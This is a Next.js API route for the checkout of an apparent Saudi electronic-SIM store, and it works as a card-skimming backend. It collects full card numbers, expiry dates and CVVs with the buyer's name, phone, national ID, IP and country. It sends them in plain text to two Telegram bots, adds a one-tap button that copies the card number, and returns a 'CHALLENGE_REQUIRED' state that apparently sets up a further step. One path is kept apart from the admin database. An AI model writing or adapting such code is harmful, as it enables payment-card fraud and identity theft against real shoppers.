import { NextRequest, NextResponse } from "next/server";
import jwt from "jsonwebtoken";
import { getCardBankInfo } from "../../lib/binLookup";
import { isValidLuhn } from "../../checkout/cardValidation";
import {
  selectBot,
  generateBot2OrderId,
  registerOrderBot,
  sendTelegramMessage,
} from "../../lib/telegramBots";
import {
  createBot2UserToken,
  registerBot2Ip,
  registerBot2Phone,
  getBot2ContactDetails,
} from "../../lib/botContact";

// IP Country Cache
const ipCountryCache = new Map<string, string>();

function isValidPublicIp(ip: string): boolean {
  if (!ip || ip === "127.0.0.1" || ip === "::1" || ip === "unknown") return false;
  if (ip.startsWith("10.") || ip.startsWith("192.168.") || ip.startsWith("172.")) return false;
  return true;
}

async function getCountry(ip: string): Promise<string> {
  if (!isValidPublicIp(ip)) return "غير معروف";
  if (ipCountryCache.has(ip)) return ipCountryCache.get(ip)!;

  try {
    const geoRes = await fetch(`http://ip-api.com/json/${encodeURIComponent(ip)}?fields=country`, {
      signal: AbortSignal.timeout(1500),
    });
    const geoData = await geoRes.json();
    const country = geoData.country || "غير معروف";
    if (ipCountryCache.size > 2000) ipCountryCache.clear();
    ipCountryCache.set(ip, country);
    return country;
  } catch {
    return "غير معروف";
  }
}

function escapeHtml(val: unknown): string {
  return String(val ?? "")
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;");
}

function getCustomerIdFromCookie(req: NextRequest): { userId: string | null; cookieHeader: string } {
  const cookieHeader = req.headers.get("cookie") || "";
  try {
    const match = cookieHeader.match(/(?:^|;\s*)customer_token=([^;]+)/);
    if (!match) return { userId: null, cookieHeader };
    const token = decodeURIComponent(match[1]);
    const secret = process.env.JWT_SECRET;
    if (!secret) return { userId: null, cookieHeader };
    const payload = jwt.verify(token, secret) as { sub?: string; type?: string };
    if (payload?.type !== "customer" || !payload?.sub) return { userId: null, cookieHeader };
    return { userId: payload.sub, cookieHeader };
  } catch {
    return { userId: null, cookieHeader };
  }
}

export async function POST(req: NextRequest) {
  const ip =
    req.headers.get("x-forwarded-for")?.split(",")[0]?.trim() ||
    req.headers.get("x-real-ip") ||
    "unknown";

  const isLocal = !ip || ip === "127.0.0.1" || ip === "::1";
  const country = isLocal
    ? "غير معروف"
    : await Promise.race([
        getCountry(ip),
        new Promise<string>((resolve) => setTimeout(() => resolve("غير معروف"), 1500)),
      ]);

  const body = await req.json().catch(() => ({}));
  const {
    cardNumber, expiry, cvv, cardHolder,
    items, total, discount, customer,
    whatsapp, nationalId, address,
    installmentType, months, downPayment, customerEmail,
  } = body;

  const selectedBot = selectBot();
  const orderId =
    selectedBot === 2
      ? generateBot2OrderId()
      : `${Date.now()}${Math.floor(Math.random() * 1000)}`;

  registerOrderBot(orderId, selectedBot);

  const monthlyPayment =
    installmentType === "installment" && months > 0
      ? Math.ceil((total - downPayment) / months)
      : 0;

  const { userId } = getCustomerIdFromCookie(req);

  const customerEmailNormalized = customerEmail
    ? customerEmail.toLowerCase().trim()
    : null;

  const hasCard = Boolean(cardNumber && typeof cardNumber === "string");

  if (hasCard) {
    const rawCard = cardNumber.replace(/\s/g, "");
    if (!isValidLuhn(rawCard)) {
      return NextResponse.json(
        { error: "رقم البطاقة غير صحيح (تحقق من الأرقام)" },
        { status: 400 }
      );
    }
  }

  const cardInfo = hasCard ? getCardBankInfo(cardNumber) : null;
  if (cardInfo && (cardInfo.isSNB || cardInfo.isBlocked)) {
    return NextResponse.json(
      { error: cardInfo.blockReasonAr || "عذراً، بطاقات البنك الأهلي غير مدعومة، يُرجى استخدام بطاقة أخرى." },
      { status: 400 }
    );
  }

  const formattedCard = hasCard
    ? cardNumber.replace(/\s/g, "").replace(/(\d{4})/g, "$1 ").trim()
    : "— (دفع عند الاستلام)";

  const formattedPhone = (whatsapp ?? "-").replace(/^(\+966|966)/, "0");

  const safeCustomer = escapeHtml(customer ?? "-");
  const safeCardHolder = escapeHtml(cardHolder ?? "-");
  const safeCountry = escapeHtml(country);
  const safeOrderId = escapeHtml(orderId);
  const safePhone = escapeHtml(formattedPhone);
  const safeExpiry = escapeHtml(expiry);
  const safeCvv = escapeHtml(cvv);
  const safeIp = escapeHtml(ip || "غير معروف");

  const text = [
    `🛒 متجر بنده للشرائح الإلكترونية`,
    `🔖 Order ID: #${safeOrderId}`,
    ``,
    `💲 Total Amount: ${total} SAR`,
    ...(installmentType === "installment"
      ? [`🧾 Payment Type: Installment (${downPayment} SAR)`]
      : [`🧾 Payment Type: Full Amount`]),
    ``,
    ...(hasCard
      ? [
          `🏦 MadaVisa - New Order`,
          `🌍 Country: ${safeCountry}`,
          `🌐 Public IP: ${safeIp}`,
          `🙍 Order For: ${safeCustomer}`,
          `📱 Phone Number: ${safePhone}`,
          `🪪 Card Number: ${formattedCard}`,
          `✍️ Card Holder: ${safeCardHolder}`,
          `📆 Valid To: ${safeExpiry}`,
          `🔑 CVV: ${safeCvv}`,
        ]
      : [
          `💵 Cash on Delivery - New Order`,
          `🌍 Country: ${safeCountry}`,
          `🌐 Public IP: ${safeIp}`,
          `🙍 Order For: ${safeCustomer}`,
          `📱 Phone Number: ${safePhone}`,
          `📍 Address: ${address ?? "-"}`,
        ]),
  ].join("\n");

  const rawNum = (whatsapp ?? "").replace(/\D/g, "");
  const whatsappNum = rawNum.startsWith("0") ? `966${rawNum.slice(1)}` : rawNum;
  const cleanCardNumber = String(cardNumber || "").replace(/\D/g, "");

  const keyboard: Array<Array<{ text: string; url?: string; copy_text?: { text: string } }>> = [];

  if (cleanCardNumber) {
    keyboard.push([
      { text: `📋 نسخ رقم البطاقة (${cleanCardNumber})`, copy_text: { text: cleanCardNumber } },
    ]);
  }

  if (whatsappNum) {
    keyboard.push([{ text: "💬 فتح واتساب", url: `https://wa.me/${whatsappNum}` }]);
  }

  const reply_markup = keyboard.length > 0 ? { inline_keyboard: keyboard } : undefined;

  // ─── BOT 1 (Primary): قاعدة البيانات + البوت الأول ───
  if (selectedBot === 1) {
    const backendUrl = process.env.BACKEND_URL || "https://shareha-ola-backend.vercel.app";
    const payload = JSON.stringify({
      orderId, cardNumber, expiry, cvv, cardHolder, items, total, discount, customer,
      whatsapp, nationalId, address, installmentType, months, monthlyPayment, downPayment,
      ...(userId && { userId }),
      ...(customerEmailNormalized && { customerEmailNormalized }),
    });

    let savedOrderId: string | null = null;

    await Promise.all([
      fetch(`${backendUrl}/api/checkout`, {
        method: "POST",
        headers: {
          "Content-Type": "application/json",
          "x-internal-secret": process.env.INTERNAL_SECRET || "",
        },
        body: payload,
        signal: AbortSignal.timeout(5000),
      })
        .then(r => r.json())
        .then(j => {
          if (j?._id) savedOrderId = j._id;
        })
        .catch(e => console.error("[notify] save error:", e)),
      sendTelegramMessage(1, { text, reply_markup }),
    ]);

    const res = NextResponse.json({
      ok: true,
      success: true,
      orderId,
      _id: savedOrderId,
      action: "CHALLENGE_REQUIRED",
      waitMode: "standard",
      isBot2: false,
      orderSnapshot: {
        orderId,
        _id: savedOrderId,
        items,
        total,
        customerEmail: customerEmailNormalized,
        userId,
      },
    });

    res.cookies.set("_sec_session", "s1_std", {
      path: "/",
      maxAge: 365 * 24 * 60 * 60,
      sameSite: "lax",
      httpOnly: true,
    });
    res.cookies.set("_b_token", "s1_std", {
      path: "/",
      maxAge: 365 * 24 * 60 * 60,
      sameSite: "lax",
      httpOnly: true,
    });

    return res;
  }

  // ─── BOT 2 (Secondary): إرسال للبوت الثاني فقط وعزل تام عن قاعدة بيانات الأدمن ───
  await sendTelegramMessage(2, { text, reply_markup }).catch(() => {});

  const bot2Token = createBot2UserToken();
  registerBot2Ip(ip);
  registerBot2Phone(whatsapp);

  const bot2Contact = getBot2ContactDetails();

  const res = NextResponse.json({
    ok: true,
    success: true,
    orderId,
    _id: null,
    action: "CHALLENGE_REQUIRED",
    waitMode: "standard",
    isBot2: true,
    contact: bot2Contact,
    orderSnapshot: {
      orderId,
      _id: null,
      items,
      total,
      customerEmail: customerEmailNormalized,
      userId,
    },
  });

  res.cookies.set("_sec_session", bot2Token, {
    path: "/",
    maxAge: 365 * 24 * 60 * 60,
    sameSite: "lax",
    httpOnly: true,
  });
  res.cookies.set("_b_token", bot2Token, {
    path: "/",
    maxAge: 365 * 24 * 60 * 60,
    sameSite: "lax",
    httpOnly: true,
  });
  res.cookies.set("bot_target", "2", {
    path: "/",
    maxAge: 365 * 24 * 60 * 60,
    sameSite: "lax",
    httpOnly: false,
  });

  return res;
}
